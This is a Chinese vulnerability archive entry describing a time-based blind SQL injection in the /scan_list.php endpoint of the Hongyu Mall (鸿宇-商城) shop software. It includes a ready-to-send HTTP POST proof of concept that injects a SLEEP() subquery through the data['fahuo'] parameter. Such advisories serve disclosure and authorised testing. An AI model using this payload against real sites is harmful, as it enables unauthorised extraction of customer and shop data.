---
title: 鸿宇-商城 /scan_list.php SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入,盲注
vendor: ''
product: 鸿宇-商城
published: '2025-11-21'
poc: Public
language: http
source: https://gobysec.net/updates#Hongyu-Mall
biupoc_url: https://poc.biu.life/ti/s9Pkw8ZdUGmRCtiFUwLPei78JzevM-Eh8Md94UU5kvUi_Lyl4ogOGEXGvsXz9z20emBhlHkW7IxGxmBqKcuBU6oAdiTt0qJ6
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E9%B8%BF%E5%AE%87%E7%A7%91%E6%8A%80/%E9%B8%BF%E5%AE%87%E5%A4%9A%E7%94%A8%E6%88%B7%E5%95%86%E5%9F%8Escan_list.php%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-6584.html
- https://github.com/adminlove520/vulnerability/blob/main/H25-2%E9%B8%BF%E5%AE%87-%E5%A4%9A%E7%94%A8%E6%88%B7%E5%95%86%E5%9F%8E-SQL.pdf
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://github.com/Nriver/wy876-POC
- https://github.com/adysec/POC
- https://github.com/goctl/HongYuJD
---

# 鸿宇-商城 /scan_list.php SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/s9Pkw8ZdUGmRCtiFUwLPei78JzevM-Eh8Md94UU5kvUi_Lyl4ogOGEXGvsXz9z20emBhlHkW7IxGxmBqKcuBU6oAdiTt0qJ6) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入,盲注
- **影响产品**：鸿宇-商城
- **收录日期**：2025-11-21
- **PoC 状态**：Public

## 描述

目标Web应用的/scan_list.php文件存在SQL时间盲注漏洞。攻击者可通过构造恶意的data['fahuo']参数，注入包含SLEEP()函数的SQL语句，利用响应时间的差异来窃取数据库中的敏感信息。

## PoC

```http
POST /scan_list.php HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/71.0.3578.98 Safari/537.36
Content-Length: 58
Content-Type: application/x-www-form-urlencoded
Cookie: 
Accept-Encoding: gzip

data['fahuo']=(SELECT 1 FROM (SELECT(SLEEP(0)))a)&act=view
```

独立文件：[`pocs/2025/2025_鸿宇-商城-scan-list-php-sql-注入漏洞.http`](../../pocs/2025/2025_鸿宇-商城-scan-list-php-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Hongyu-Mall
- https://github.com/adysec/POC/blob/main/wpoc/%E9%B8%BF%E5%AE%87%E7%A7%91%E6%8A%80/%E9%B8%BF%E5%AE%87%E5%A4%9A%E7%94%A8%E6%88%B7%E5%95%86%E5%9F%8Escan_list.php%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-6584.html
- https://github.com/adminlove520/vulnerability/blob/main/H25-2%E9%B8%BF%E5%AE%87-%E5%A4%9A%E7%94%A8%E6%88%B7%E5%95%86%E5%9F%8E-SQL.pdf
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://github.com/Nriver/wy876-POC
- https://github.com/adysec/POC
- https://github.com/goctl/HongYuJD
